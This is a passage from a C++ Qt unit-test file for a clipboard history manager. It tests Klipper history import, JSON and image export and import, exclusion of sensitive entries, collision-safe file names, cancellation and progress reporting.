            " VALUES ('c', 1500000700.0, 1500000700.0, 'image/png', NULL, 0)")));
        db.close();
        db = QSqlDatabase();
        QSqlDatabase::removeDatabase(connectionName);
    }

    // An entry that also exists in the local history must merge, not duplicate.
    // The importer hashes tag + NUL + payload (same as live captures do).
    ClipboardRecord existing;
    existing.type = ContentType::Text;
    existing.textData = QStringLiteral("first klipper entry");
    existing.preview = existing.textData;
    existing.timestamp = 1000;
    existing.hash = QCryptographicHash::hash(QByteArrayLiteral("text\0first klipper entry"),
                                             QCryptographicHash::Sha256)
                        .toHex();
    QVERIFY(m_storage->insertOrUpdate(existing) > 0);

    const auto result = m_io->importKlipperHistory(klipperPath);
    QVERIFY2(result.ok, qPrintable(result.error));
    QCOMPARE(result.entriesImported, 1); // the starred one
    QCOMPARE(result.entriesMerged, 1); // the one already present
    QCOMPARE(result.entriesSkipped, 1); // the imageless row

    const auto rows = m_storage->fetchAll(FilterSpec{});
    QCOMPARE(rows.size(), 2);

    // Starred becomes pinned, Klipper's copy time is preserved (seconds → ms).
    FilterSpec pinned;
    pinned.pinnedOnly = true;
    const auto pinnedRows = m_storage->fetchAll(pinned);
    QCOMPARE(pinnedRows.size(), 1);
    QCOMPARE(pinnedRows.first().preview, QStringLiteral("starred klipper entry"));
    QCOMPARE(pinnedRows.first().timestamp, qint64(1500000500) * 1000);
    QCOMPARE(pinnedRows.first().sourceApp, QStringLiteral("klipper"));

    // Importing again changes nothing (content-hash dedup) and reports merges.
    const auto again = m_io->importKlipperHistory(klipperPath);
    QVERIFY2(again.ok, qPrintable(again.error));
    QCOMPARE(again.entriesImported, 0);
    QCOMPARE(m_storage->fetchAll(FilterSpec{}).size(), 2);

    // A file that is not a Klipper database is rejected with a reason.
    const QString junk = m_dir.filePath(QStringLiteral("not-klipper.sqlite"));
    {
        QFile file(junk);
        QVERIFY(file.open(QIODevice::WriteOnly));
        file.write("not a database");
    }
    const auto bad = m_io->importKlipperHistory(junk);
    QVERIFY(!bad.ok);
    QVERIFY(!bad.error.isEmpty());

    const auto missing = m_io->importKlipperHistory(m_dir.filePath(QStringLiteral("absent.sqlite")));
    QVERIFY(!missing.ok);
    QVERIFY(!missing.error.isEmpty());
}

void TestExportImport::rejectsMalformedImportFiles()
{
    const QString malformed = m_dir.filePath(QStringLiteral("malformed.json"));
    {
        QFile file(malformed);
        QVERIFY(file.open(QIODevice::WriteOnly | QIODevice::Truncate));
        QVERIFY(file.write("not json") > 0);
    }
    auto result = m_io->importFromFile(malformed, ExportImportManager::ImportMode::Merge);
    QVERIFY(!result.ok);
    QVERIFY(!result.error.isEmpty());
    QCOMPARE(m_storage->stats().entryCount, qint64(0));

    const QString wrongFormat = m_dir.filePath(QStringLiteral("wrong-format.json"));
    {
        QFile file(wrongFormat);
        QVERIFY(file.open(QIODevice::WriteOnly | QIODevice::Truncate));
        QVERIFY(file.write(R"({"format":"other","version":1})") > 0);
    }
    result = m_io->importFromFile(wrongFormat, ExportImportManager::ImportMode::Merge);
    QVERIFY(!result.ok);
    QVERIFY(!result.error.isEmpty());

    const QString newer = m_dir.filePath(QStringLiteral("newer.json"));
    {
        QFile file(newer);
        QVERIFY(file.open(QIODevice::WriteOnly | QIODevice::Truncate));
        QVERIFY(file.write(R"({"format":"egoboard-export","version":3})") > 0);
    }
    result = m_io->importFromFile(newer, ExportImportManager::ImportMode::Merge);
    QVERIFY(!result.ok);
    QVERIFY(result.error.contains(QStringLiteral("newer"), Qt::CaseInsensitive));
}

void TestExportImport::olderVersionExportStillImports()
{
    // P1 data safety: a version-1 export (sparse keys, no newer fields)
    // imports cleanly into the current schema — old backups keep working.
    const QString path = m_dir.filePath(QStringLiteral("v1-export.json"));
    {
        QFile file(path);
        QVERIFY(file.open(QIODevice::WriteOnly | QIODevice::Truncate));
        QVERIFY(file.write(R"({"format":"egoboard-export","version":1,)"
                           R"("groups":[{"id":7,"name":"OldGroup"}],)"
                           R"("entries":[{"hash":"v1hash","timestamp":4242,)"
                           R"("type":"text","text":"legacy payload"}]})")
                > 0);
    }
    const auto result = m_io->importFromFile(path, ExportImportManager::ImportMode::Merge);
    QVERIFY2(result.ok, qPrintable(result.error));
    QCOMPARE(result.entriesImported, 1);
    QCOMPARE(result.groupsImported, 1);
    QCOMPARE(m_storage->stats().entryCount, qint64(1));

    // Content survives the sparse round-trip; absent keys read as defaults.
    // (fetchPage rows are light — no text payload — so re-read the full row.)
    const auto page = m_storage->fetchPage({}, {}, 10);
    QCOMPARE(page.size(), 1);
    QCOMPARE(page.first().timestamp, qint64(4242));
    ClipboardRecord full;
    QVERIFY(m_storage->fetchFull(page.first().id, &full));
    QCOMPARE(full.textData, QStringLiteral("legacy payload"));
    QVERIFY(!full.pinned);
    const auto groups = m_bookmarks->groups();
    QCOMPARE(groups.size(), 1);
    QCOMPARE(groups.first().name, QStringLiteral("OldGroup"));
}

void TestExportImport::reportsExportWriteErrors()
{
    ExportImportManager::ExportRequest request;
    request.path = m_dir.filePath(QStringLiteral("missing-directory/export.json"));
    QString error;
    QVERIFY(!m_io->exportToFile(request, &error));
    QVERIFY(!error.isEmpty());
}

qint64 TestExportImport::seedImage(StorageManager *storage, const QByteArray &hash,
                                   const QByteArray &blob, qint64 timestamp, const QString &app,
                                   bool pinned, bool sensitive, const QString &text)
{
    ClipboardRecord record;
    record.hash = hash;
    record.type = ContentType::Image;
    record.blobData = blob;
    record.hasBlob = !blob.isEmpty();
    record.textData = text;
    record.preview = QStringLiteral("image");
    record.timestamp = timestamp;
    record.sizeBytes = blob.size();
    record.sourceApp = app;
    record.pinned = pinned;
    record.sensitive = sensitive;
    const qint64 id = storage->insertOrUpdate(record);
    if (id == 0)
        qWarning("seedImage: insert failed for hash %s", hash.constData());
    return id;
}

QJsonObject TestExportImport::readImageManifest(const QString &manifestPath)
{
    QFile file(manifestPath);
    if (manifestPath.isEmpty() || !file.open(QIODevice::ReadOnly)) {
        qWarning("readImageManifest: cannot open %s", qPrintable(manifestPath));
        return {};
    }
    QJsonParseError parseError{};
    const QJsonDocument document = QJsonDocument::fromJson(file.readAll(), &parseError);
    if (parseError.error != QJsonParseError::NoError || !document.isObject()) {
        qWarning("readImageManifest: invalid JSON in %s", qPrintable(manifestPath));
        return {};
    }
    const QJsonObject root = document.object();
    if (root.value(QStringLiteral("format")).toString() != QStringLiteral("egoboard-image-export")
        || root.value(QStringLiteral("version")).toInt() != 1) {
        qWarning("readImageManifest: unexpected schema in %s", qPrintable(manifestPath));
        return {};
    }
    return root;
}

void TestExportImport::exportsImagesForSelectionScope()
{
    const qint64 first = seedImage(m_storage, QByteArrayLiteral("img-a"),
                                   QByteArrayLiteral("PNG-DATA-A"), 1700000000000);
    const qint64 second = seedImage(m_storage, QByteArrayLiteral("img-b"),
                                    QByteArrayLiteral("PNG-DATA-B"), 1700000001000);
    seed(m_storage, m_bookmarks); // 3 text entries: skipped as non-images

    ExportImportManager::ImageExportRequest request;
    request.scope = ExportImportManager::ImageExportRequest::Scope::Selection;
    request.entryIds = {first, second, first}; // duplicates collapse to one file each
    request.dir = m_dir.filePath(QStringLiteral("images-selection"));
    int progressCalls = 0;
    int lastExported = -1;
    const auto result = m_io->exportImages(
        request, nullptr,
        [&](int exported, int skipped, qint64 bytes) {
            ++progressCalls;
            lastExported = exported;
            Q_UNUSED(skipped);
            Q_UNUSED(bytes);
        });
    QVERIFY2(result.ok, qPrintable(result.error));
    QVERIFY(!result.canceled);
    QCOMPARE(result.exported, 2);
    QCOMPARE(result.skippedNonImage, 0); // selection listed images only
    QCOMPARE(result.skippedNoBlob, 0);
    QCOMPARE(result.skippedSensitive, 0);
    QCOMPARE(result.bytesWritten, qint64(QByteArrayLiteral("PNG-DATA-A").size()
                                         + QByteArrayLiteral("PNG-DATA-B").size()));
    QCOMPARE(result.files.size(), 2);
    QVERIFY(progressCalls > 0);
    QCOMPARE(lastExported, 2);
    for (const QString &path : result.files) {
        QVERIFY(path.endsWith(QStringLiteral(".png")));
        QFile file(path);
        QVERIFY2(file.open(QIODevice::ReadOnly), qPrintable(path));
        const QByteArray payload = file.readAll();
        QVERIFY(payload == QByteArrayLiteral("PNG-DATA-A")
                || payload == QByteArrayLiteral("PNG-DATA-B"));
    }

    const QJsonObject root = readImageManifest(result.manifestPath);
    QCOMPARE(root.value(QStringLiteral("scope")).toString(), QStringLiteral("selection"));
    const QJsonArray files = root.value(QStringLiteral("files")).toArray();
    QCOMPARE(files.size(), 2);
    QSet<qint64> manifestIds;
    for (const auto &value : files) {
        const QJsonObject entry = value.toObject();
        QVERIFY(!entry.value(QStringLiteral("file")).toString().isEmpty());
        manifestIds.insert(qint64(entry.value(QStringLiteral("id")).toDouble()));
        QCOMPARE(entry.value(QStringLiteral("sourceApp")).toString(), QStringLiteral("camera"));
        // Payload text stays out of the manifest unless explicitly requested.
        QVERIFY(!entry.contains(QStringLiteral("text")));
    }
    QVERIFY(manifestIds.contains(first));
    QVERIFY(manifestIds.contains(second));
    // The history itself is untouched by the export.
    QCOMPARE(m_storage->stats().entryCount, qint64(5));
}

void TestExportImport::exportsImagesForFilterScope()
{
    seedImage(m_storage, QByteArrayLiteral("img-cam"), QByteArrayLiteral("PNG-CAM"), 1700000000000,
              QStringLiteral("camera"));
    seedImage(m_storage, QByteArrayLiteral("img-shot"), QByteArrayLiteral("PNG-SHOT"),
              1700000001000, QStringLiteral("screenshot-tool"));
    seed(m_storage, m_bookmarks); // text entries from "seeder"

    ExportImportManager::ImageExportRequest request;
    request.scope = ExportImportManager::ImageExportRequest::Scope::CurrentFilter;
    request.filter.sourceApp = QStringLiteral("camera");
    request.filter.contentType = int(ContentType::Image);
    request.dir = m_dir.filePath(QStringLiteral("images-filter"));
    const auto result = m_io->exportImages(request);
    QVERIFY2(result.ok, qPrintable(result.error));
    QCOMPARE(result.exported, 1);
    QCOMPARE(result.files.size(), 1);
    const QJsonObject root = readImageManifest(result.manifestPath);
    QCOMPARE(root.value(QStringLiteral("scope")).toString(), QStringLiteral("filter"));
    const QJsonArray files = root.value(QStringLiteral("files")).toArray();
    QCOMPARE(files.size(), 1);
    QCOMPARE(files.first().toObject().value(QStringLiteral("sourceApp")).toString(),
             QStringLiteral("camera"));
}

void TestExportImport::exportsImagesForPinnedAndGroupSubtree()
{
    const qint64 pinned = seedImage(m_storage, QByteArrayLiteral("img-pin"),
                                    QByteArrayLiteral("PNG-PIN"), 1700000000000,
                                    QStringLiteral("camera"), true);
    const qint64 plain = seedImage(m_storage, QByteArrayLiteral("img-plain"),
                                   QByteArrayLiteral("PNG-PLAIN"), 1700000001000);
    const qint64 group = m_bookmarks->createGroup(QStringLiteral("Shots"), 0,
                                                  QStringLiteral("#3daee9"), QStringLiteral("folder"));
    QVERIFY(group != 0);
    QVERIFY(m_bookmarks->assignEntry(pinned, group));
    QVERIFY(m_bookmarks->assignEntry(plain, group));

    ExportImportManager::ImageExportRequest request;
    request.scope = ExportImportManager::ImageExportRequest::Scope::PinnedOnly;
    request.dir = m_dir.filePath(QStringLiteral("images-pinned"));
    const auto pinnedResult = m_io->exportImages(request);
    QVERIFY2(pinnedResult.ok, qPrintable(pinnedResult.error));
    QCOMPARE(pinnedResult.exported, 1);
    QCOMPARE(pinnedResult.files.size(), 1);

    request.scope = ExportImportManager::ImageExportRequest::Scope::GroupSubtree;
    request.groupId = group;
    request.dir = m_dir.filePath(QStringLiteral("images-group"));
    const auto groupResult = m_io->exportImages(request);
    QVERIFY2(groupResult.ok, qPrintable(groupResult.error));
    QCOMPARE(groupResult.exported, 2);
    const QJsonObject root = readImageManifest(groupResult.manifestPath);
    QCOMPARE(root.value(QStringLiteral("scope")).toString(), QStringLiteral("group"));
    QCOMPARE(root.value(QStringLiteral("files")).toArray().size(), 2);
}

void TestExportImport::skipsEntriesWithoutStoredBlob()
{
    seedImage(m_storage, QByteArrayLiteral("img-blob"), QByteArrayLiteral("PNG-REAL"),
              1700000000000);
    // Image entry whose blob never arrived (e.g. capped capture): reported as
    // skipped instead of producing an empty file.
    seedImage(m_storage, QByteArrayLiteral("img-empty"), QByteArray(), 1700000001000);
    ClipboardRecord text;
    text.hash = QByteArrayLiteral("txt-1");
    text.type = ContentType::Text;
    text.textData = QStringLiteral("not an image");
    text.preview = text.textData;
    text.timestamp = 1700000002000;
    QVERIFY(m_storage->insertOrUpdate(text) != 0);

    ExportImportManager::ImageExportRequest request;
    request.scope = ExportImportManager::ImageExportRequest::Scope::Everything;
    request.dir = m_dir.filePath(QStringLiteral("images-skipped"));
    const auto result = m_io->exportImages(request);
    QVERIFY2(result.ok, qPrintable(result.error));
    QCOMPARE(result.exported, 1);
    QCOMPARE(result.skippedNoBlob, 1);
    QCOMPARE(result.skippedNonImage, 1);
    QCOMPARE(result.files.size(), 1);
    const QDir dir(request.dir);
    QCOMPARE(dir.entryList(QStringList{QStringLiteral("*.png")}, QDir::Files).size(), 1);
}

void TestExportImport::excludesSensitiveImagesByDefault()
{
    seedImage(m_storage, QByteArrayLiteral("img-safe"), QByteArrayLiteral("PNG-SAFE"),
              1700000000000);
    seedImage(m_storage, QByteArrayLiteral("img-secret"), QByteArrayLiteral("PNG-SECRET"),
              1700000001000, QStringLiteral("camera"), false, true);

    ExportImportManager::ImageExportRequest request;
    request.scope = ExportImportManager::ImageExportRequest::Scope::Everything;
    request.dir = m_dir.filePath(QStringLiteral("images-nosensitive"));
    const auto result = m_io->exportImages(request);
    QVERIFY2(result.ok, qPrintable(result.error));
    QCOMPARE(result.exported, 1);
    QCOMPARE(result.skippedSensitive, 1);
    const QJsonObject root = readImageManifest(result.manifestPath);
    QCOMPARE(root.value(QStringLiteral("includeSensitive")).toBool(), false);
    QCOMPARE(root.value(QStringLiteral("files")).toArray().size(), 1);
}

void TestExportImport::includesSensitiveImagesWhenOptedIn()
{
    seedImage(m_storage, QByteArrayLiteral("img-safe"), QByteArrayLiteral("PNG-SAFE"),
              1700000000000);
    seedImage(m_storage, QByteArrayLiteral("img-secret"), QByteArrayLiteral("PNG-SECRET"),
              1700000001000, QStringLiteral("camera"), false, true);
    QVERIFY(m_storage->addTag(2, QStringLiteral("private")));
    QVERIFY(m_storage->setOcrText(2, QStringLiteral("recognized secret")));

    ExportImportManager::ImageExportRequest request;
    request.scope = ExportImportManager::ImageExportRequest::Scope::Everything;
    request.includeSensitive = true;
    request.dir = m_dir.filePath(QStringLiteral("images-sensitive"));
    const auto result = m_io->exportImages(request);
    QVERIFY2(result.ok, qPrintable(result.error));
    QCOMPARE(result.exported, 2);
    QCOMPARE(result.skippedSensitive, 0);
    const QJsonObject root = readImageManifest(result.manifestPath);
    QCOMPARE(root.value(QStringLiteral("includeSensitive")).toBool(), true);
    const QJsonArray files = root.value(QStringLiteral("files")).toArray();
    QCOMPARE(files.size(), 2);
    // Metadata (tags, OCR) travels with the manifest entry.
    bool sawTags = false;
    bool sawOcr = false;
    for (const auto &value : files) {
        const QJsonObject entry = value.toObject();
        if (entry.value(QStringLiteral("id")).toDouble() == 2.0) {
            sawTags = entry.value(QStringLiteral("tags")).toArray().size() == 1;
            sawOcr = entry.value(QStringLiteral("ocrText")).toString()
                == QStringLiteral("recognized secret");
        }
    }
    QVERIFY(sawTags);
    QVERIFY(sawOcr);
}

void TestExportImport::excludesSensitiveEntriesByDefault()
{
    seed(m_storage, m_bookmarks);
    ClipboardRecord secret;
    secret.hash = QByteArrayLiteral("hash-secret");
    secret.type = ContentType::Text;
    secret.textData = QStringLiteral("hunter2-token");
    secret.preview = secret.textData;
    secret.timestamp = 2000;
    secret.sizeBytes = secret.textData.size();
    secret.sensitive = true;
    QVERIFY(m_storage->insertOrUpdate(secret) != 0);

    ExportImportManager::ExportRequest request;
    request.scope = ExportImportManager::Scope::Everything;
    request.path = m_dir.filePath(QStringLiteral("nosensitive.json"));
    QString error;
    int skipped = -1;
    QVERIFY2(m_io->exportToFile(request, &error, nullptr, {}, &skipped), qPrintable(error));
    QCOMPARE(skipped, 1);

    QFile file(request.path);
    QVERIFY(file.open(QIODevice::ReadOnly));
    const QJsonDocument document = QJsonDocument::fromJson(file.readAll());
    QVERIFY(document.isObject());
    const QJsonArray entries = document.object().value(QStringLiteral("entries")).toArray();
    QCOMPARE(entries.size(), 3);
    for (const auto &value : entries)
        QVERIFY(!value.toObject().value(QStringLiteral("text")).toString().contains(
            QStringLiteral("hunter2")));
}

void TestExportImport::includesSensitiveEntriesWhenOptedIn()
{
    seed(m_storage, m_bookmarks);
    ClipboardRecord secret;
    secret.hash = QByteArrayLiteral("hash-secret");
    secret.type = ContentType::Text;
    secret.textData = QStringLiteral("hunter2-token");
    secret.preview = secret.textData;
    secret.timestamp = 2000;
    secret.sizeBytes = secret.textData.size();
    secret.sensitive = true;
    QVERIFY(m_storage->insertOrUpdate(secret) != 0);

    ExportImportManager::ExportRequest request;
    request.scope = ExportImportManager::Scope::Everything;
    request.path = m_dir.filePath(QStringLiteral("withsensitive.json"));
    request.includeSensitive = true;
    QString error;
    int skipped = -1;
    QVERIFY2(m_io->exportToFile(request, &error, nullptr, {}, &skipped), qPrintable(error));
    QCOMPARE(skipped, 0);

    QFile file(request.path);
    QVERIFY(file.open(QIODevice::ReadOnly));
    const QJsonDocument document = QJsonDocument::fromJson(file.readAll());
    QVERIFY(document.isObject());
    const QJsonArray entries = document.object().value(QStringLiteral("entries")).toArray();
    QCOMPARE(entries.size(), 4);
}

void TestExportImport::neverOverwritesAndUsesCollisionSafeNames()
{
    // Same capture timestamp twice: the row id keeps the names distinct.
    const qint64 first = seedImage(m_storage, QByteArrayLiteral("img-dup-a"),
                                   QByteArrayLiteral("PNG-DUP-A"), 1700000000000);
    const qint64 second = seedImage(m_storage, QByteArrayLiteral("img-dup-b"),
                                    QByteArrayLiteral("PNG-DUP-B"), 1700000000000);
    QVERIFY(first != second);

    // A pre-existing user file at the first image's deterministic name must
    // survive: the exporter takes a `-2` suffix instead of overwriting.
    const QString stamp = QDateTime::fromMSecsSinceEpoch(1700000000000)
                              .toString(QStringLiteral("yyyyMMdd-HHmmss-zzz"));
    const QString clashingName = QStringLiteral("egoboard-%1-%2-%3.png")
                                     .arg(stamp)
                                     .arg(first)
                                     .arg(QString::fromLatin1(QByteArrayLiteral("img-dup-a").left(8)));
    const QString targetDir = m_dir.filePath(QStringLiteral("images-collision"));
    QVERIFY(QDir().mkpath(targetDir));
    {
        QFile clash(targetDir + QLatin1Char('/') + clashingName);
        QVERIFY(clash.open(QIODevice::WriteOnly | QIODevice::Truncate));
        QVERIFY(clash.write("user content") > 0);
    }
    // Same for the manifest: a sentinel manifest.json forces a numbered one.
    {
        QFile sentinel(targetDir + QStringLiteral("/manifest.json"));
        QVERIFY(sentinel.open(QIODevice::WriteOnly | QIODevice::Truncate));
        QVERIFY(sentinel.write("sentinel") > 0);
    }

    ExportImportManager::ImageExportRequest request;
    request.scope = ExportImportManager::ImageExportRequest::Scope::Everything;
    request.dir = targetDir;
    const auto result = m_io->exportImages(request);
    QVERIFY2(result.ok, qPrintable(result.error));
    QCOMPARE(result.exported, 2);
    // Both files are distinct and neither is the clashing name.
    QCOMPARE(result.files.size(), 2);
    QVERIFY(result.files.at(0) != result.files.at(1));
    QVERIFY(!result.files.at(0).endsWith(clashingName));
    QVERIFY(!result.files.at(1).endsWith(clashingName));
    bool sawSuffixed = false;
    for (const QString &path : result.files)
        sawSuffixed = sawSuffixed || QFileInfo(path).fileName().contains(QStringLiteral("-2.png"));
    QVERIFY(sawSuffixed);
    // The user's files are byte-identical afterwards.
    {
        QFile clash(targetDir + QLatin1Char('/') + clashingName);
        QVERIFY(clash.open(QIODevice::ReadOnly));
        QCOMPARE(clash.readAll(), QByteArrayLiteral("user content"));
        QFile sentinel(targetDir + QStringLiteral("/manifest.json"));
        QVERIFY(sentinel.open(QIODevice::ReadOnly));
        QCOMPARE(sentinel.readAll(), QByteArrayLiteral("sentinel"));
    }
    QVERIFY(result.manifestPath.endsWith(QStringLiteral("manifest-2.json")));
    const QJsonObject root = readImageManifest(result.manifestPath);
    QCOMPARE(root.value(QStringLiteral("files")).toArray().size(), 2);
}

void TestExportImport::cancelLeavesNoManifest()
{
    seedImage(m_storage, QByteArrayLiteral("img-a"), QByteArrayLiteral("PNG-A"), 1700000000000);
    seedImage(m_storage, QByteArrayLiteral("img-b"), QByteArrayLiteral("PNG-B"), 1700000001000);

    ExportImportManager::ImageExportRequest request;
    request.scope = ExportImportManager::ImageExportRequest::Scope::Everything;
    request.dir = m_dir.filePath(QStringLiteral("images-canceled"));
    std::atomic<bool> cancel{true}; // canceled before the first batch
    const auto result = m_io->exportImages(request, &cancel);
    QVERIFY(!result.ok);
    QVERIFY(result.canceled);
    QVERIFY(!result.error.isEmpty());
    QVERIFY(result.manifestPath.isEmpty());
    QVERIFY(!QFile::exists(request.dir + QStringLiteral("/manifest.json")));
    QCOMPARE(result.exported, 0);
}

void TestExportImport::manifestOmitsPayloadTextUnlessOptedIn()
{
    seedImage(m_storage, QByteArrayLiteral("img-t"), QByteArrayLiteral("PNG-T"), 1700000000000,
              QStringLiteral("camera"), false, false, QStringLiteral("alt text payload"));

    ExportImportManager::ImageExportRequest request;
    request.scope = ExportImportManager::ImageExportRequest::Scope::Everything;
    request.dir = m_dir.filePath(QStringLiteral("images-notext"));
    const auto plain = m_io->exportImages(request);
    QVERIFY2(plain.ok, qPrintable(plain.error));
    QJsonArray files = readImageManifest(plain.manifestPath).value(QStringLiteral("files")).toArray();
    QCOMPARE(files.size(), 1);
    QVERIFY(!files.first().toObject().contains(QStringLiteral("text")));

    request.includeText = true;
    request.dir = m_dir.filePath(QStringLiteral("images-withtext"));
    const auto withText = m_io->exportImages(request);
    QVERIFY2(withText.ok, qPrintable(withText.error));
    const QJsonObject root = readImageManifest(withText.manifestPath);
    QCOMPARE(root.value(QStringLiteral("includeText")).toBool(), true);
    files = root.value(QStringLiteral("files")).toArray();
    QCOMPARE(files.size(), 1);
    QCOMPARE(files.first().toObject().value(QStringLiteral("text")).toString(),
             QStringLiteral("alt text payload"));
}

void TestExportImport::reportsUnwritableImageTarget()
{
    seedImage(m_storage, QByteArrayLiteral("img-a"), QByteArrayLiteral("PNG-A"), 1700000000000);
    // A regular file where the folder should be: mkpath fails deterministically.
    const QString blocker = m_dir.filePath(QStringLiteral("blocker"));
    {
        QFile file(blocker);
        QVERIFY(file.open(QIODevice::WriteOnly | QIODevice::Truncate));
        QVERIFY(file.write("block") > 0);
    }
    ExportImportManager::ImageExportRequest request;
    request.scope = ExportImportManager::ImageExportRequest::Scope::Everything;
    request.dir = blocker + QStringLiteral("/subfolder");
    const auto result = m_io->exportImages(request);
    QVERIFY(!result.ok);
    QVERIFY(!result.canceled);
    QVERIFY(!result.error.isEmpty());
    QVERIFY(result.manifestPath.isEmpty());
}

void TestExportImport::exportsImagesAsJpegThroughEncoderHook()
{
    const qint64 first = seedImage(m_storage, QByteArrayLiteral("img-a"),
                                   QByteArrayLiteral("PNG-DATA-A"), 1700000000000);
    const qint64 second = seedImage(m_storage, QByteArrayLiteral("img-b"),
                                    QByteArrayLiteral("PNG-DATA-B"), 1700000001000);
    // Core stays GUI-free: the caller converts (the app passes a QImage-based
    // encoder); this fake stands in for it and proves the hook contract.
    QSet<qint64> encodedIds;
    ExportImportManager::ImageEncoder fakeJpeg =
        [&](const QByteArray &storedPng, qint64 entryId, QString *extension, QString *) {
            encodedIds.insert(entryId);
            if (extension)
                *extension = QStringLiteral("jpg");
            return QByteArrayLiteral("JPEG:") + storedPng;
        };

    ExportImportManager::ImageExportRequest request;
    request.scope = ExportImportManager::ImageExportRequest::Scope::Selection;
    request.entryIds = {first, second};
    request.fileFormat = ExportImportManager::ImageExportRequest::ImageFileFormat::Jpeg;
    request.jpegQuality = 70;
    request.dir = m_dir.filePath(QStringLiteral("images-jpeg"));
    const auto result = m_io->exportImages(request, nullptr, {}, fakeJpeg);
    QVERIFY2(result.ok, qPrintable(result.error));
    QCOMPARE(result.exported, 2);
    QCOMPARE(result.bytesWritten,
             qint64(QByteArrayLiteral("JPEG:PNG-DATA-A").size()
                    + QByteArrayLiteral("JPEG:PNG-DATA-B").size()));
    QVERIFY(encodedIds.contains(first));
    QVERIFY(encodedIds.contains(second));
    for (const QString &path : result.files) {
        QVERIFY(path.endsWith(QStringLiteral(".jpg")));
        QFile file(path);
        QVERIFY2(file.open(QIODevice::ReadOnly), qPrintable(path));
        QVERIFY(file.readAll().startsWith(QByteArrayLiteral("JPEG:")));
    }
    const QJsonObject root = readImageManifest(result.manifestPath);
    QCOMPARE(root.value(QStringLiteral("fileFormat")).toString(), QStringLiteral("jpeg"));
    QCOMPARE(root.value(QStringLiteral("jpegQuality")).toInt(), 70);
    const QJsonArray files = root.value(QStringLiteral("files")).toArray();
    QCOMPARE(files.size(), 2);
    for (const auto &value : files)
        QVERIFY(value.toObject().value(QStringLiteral("file")).toString().endsWith(
            QStringLiteral(".jpg")));
}

void TestExportImport::reportsEncoderFailuresWithoutManifest()
{
    seedImage(m_storage, QByteArrayLiteral("img-a"), QByteArrayLiteral("PNG-A"), 1700000000000);
    seedImage(m_storage, QByteArrayLiteral("img-b"), QByteArrayLiteral("PNG-B"), 1700000001000);
    ExportImportManager::ImageEncoder failing =
        [](const QByteArray &, qint64 entryId, QString *, QString *error) {
            if (error)
                *error = QStringLiteral("no decoder for entry %1").arg(entryId);
            return QByteArray();
        };

    ExportImportManager::ImageExportRequest request;
    request.scope = ExportImportManager::ImageExportRequest::Scope::Everything;
    request.fileFormat = ExportImportManager::ImageExportRequest::ImageFileFormat::Jpeg;
    request.dir = m_dir.filePath(QStringLiteral("images-encode-fail"));
    const auto result = m_io->exportImages(request, nullptr, {}, failing);
    QVERIFY(!result.ok);
    QVERIFY(!result.canceled);
    QVERIFY(result.error.contains(QStringLiteral("no decoder")));
    QVERIFY(result.manifestPath.isEmpty());
    QVERIFY(!QFile::exists(request.dir + QStringLiteral("/manifest.json")));
}

void TestExportImport::requiresEncoderForJpegFormat()
{
    seedImage(m_storage, QByteArrayLiteral("img-a"), QByteArrayLiteral("PNG-A"), 1700000000000);

    ExportImportManager::ImageExportRequest request;
    request.scope = ExportImportManager::ImageExportRequest::Scope::Everything;
    request.fileFormat = ExportImportManager::ImageExportRequest::ImageFileFormat::Jpeg;
    request.dir = m_dir.filePath(QStringLiteral("images-no-encoder"));
    const auto result = m_io->exportImages(request); // no encoder hooked up
    QVERIFY(!result.ok);
    QVERIFY(!result.canceled);
    QVERIFY(!result.error.isEmpty());
    QCOMPARE(result.exported, 0);
    QVERIFY(result.manifestPath.isEmpty());
}

void TestExportImport::exportJsonReportsProgressToTotal()
{
    // U11 (G9): progress is monotonic and ends at (total, total).
    seed(m_storage, m_bookmarks);
    QVector<QPair<int, int>> calls;
    ExportImportManager::ExportRequest request;
    request.scope = ExportImportManager::Scope::Everything;
    request.path = m_dir.filePath(QStringLiteral("progress.json"));
    QString error;
    QVERIFY2(m_io->exportToFile(request, &error, nullptr,
                                [&](int done, int total) { calls.append({done, total}); }),
             qPrintable(error));
    QVERIFY(!calls.isEmpty());
    for (int i = 1; i < calls.size(); ++i) {
        QVERIFY(calls.at(i).first >= calls.at(i - 1).first); // done never goes back
        QVERIFY(calls.at(i).second >= calls.at(i - 1).second); // nor does total
    }
    QCOMPARE(calls.last().first, calls.last().second);
    QVERIFY(calls.last().second >= 3);
}

void TestExportImport::exportJsonCancelBeforeStartWritesNothing()
{
    seed(m_storage, m_bookmarks);
    ExportImportManager::ExportRequest request;
    request.scope = ExportImportManager::Scope::Everything;
    request.path = m_dir.filePath(QStringLiteral("canceled-before.json"));
    std::atomic<bool> cancel{true}; // canceled before the first byte
    QString error;
    QVERIFY(!m_io->exportToFile(request, &error, &cancel, {}));
    QVERIFY(error.contains(QStringLiteral("canceled")));
    QVERIFY(!QFile::exists(request.path));
}

void TestExportImport::exportJsonCancelMidRunWritesNothing()
{
    // 300 entries span two 200-row gather pages; canceling in the first
    // page's callback aborts before any file is opened.
    for (int i = 0; i < 300; ++i) {
        ClipboardRecord record;
        record.hash = QByteArrayLiteral("cancel-bulk-") + QByteArray::number(i);
        record.type = ContentType::Text;
        record.textData = QStringLiteral("payload %1").arg(i);
        record.preview = record.textData;
        record.timestamp = 1000 + i;
        record.sizeBytes = record.textData.size();
        record.sourceApp = QStringLiteral("seeder");
        QVERIFY(m_storage->insertOrUpdate(record) > 0);
    }
    ExportImportManager::ExportRequest request;
    request.scope = ExportImportManager::Scope::Everything;
    request.path = m_dir.filePath(QStringLiteral("canceled-mid.json"));
    std::atomic<bool> cancel{false};
    QString error;
    QVERIFY(!m_io->exportToFile(request, &error, &cancel,
                                [&](int done, int) {
                                    if (done >= 64)
                                        cancel.store(true, std::memory_order_relaxed);
                                }));
    QVERIFY(error.contains(QStringLiteral("canceled")));
    QVERIFY(!QFile::exists(request.path)); // gather/serialize abort: no file
}

void TestExportImport::importCancelBeforeStartImportsNothing()
{
    seed(m_storage, m_bookmarks);
    const QString path = m_dir.filePath(QStringLiteral("cancel-import.json"));
    ExportImportManager::ExportRequest request;
    request.scope = ExportImportManager::Scope::Everything;
    request.path = path;
    QString error;
    QVERIFY2(m_io->exportToFile(request, &error), qPrintable(error));

    init(); // fresh database
    QSignalSpy resetSpy(m_storage, &StorageManager::storageReset);
    std::atomic<bool> cancel{true};
    const auto result = m_io->importFromFile(path, ExportImportManager::ImportMode::Merge,
                                             &cancel, {});
    QVERIFY(!result.ok);
    QVERIFY(result.error.contains(QStringLiteral("canceled")));
    QCOMPARE(m_storage->stats().entryCount, qint64(0));
    QCOMPARE(resetSpy.count(), 0); // no reset: nothing changed
}

void TestExportImport::importCancelMidRunRollsBack()
{
    // Overwrite wipes first inside the bulk transaction: canceling mid-run
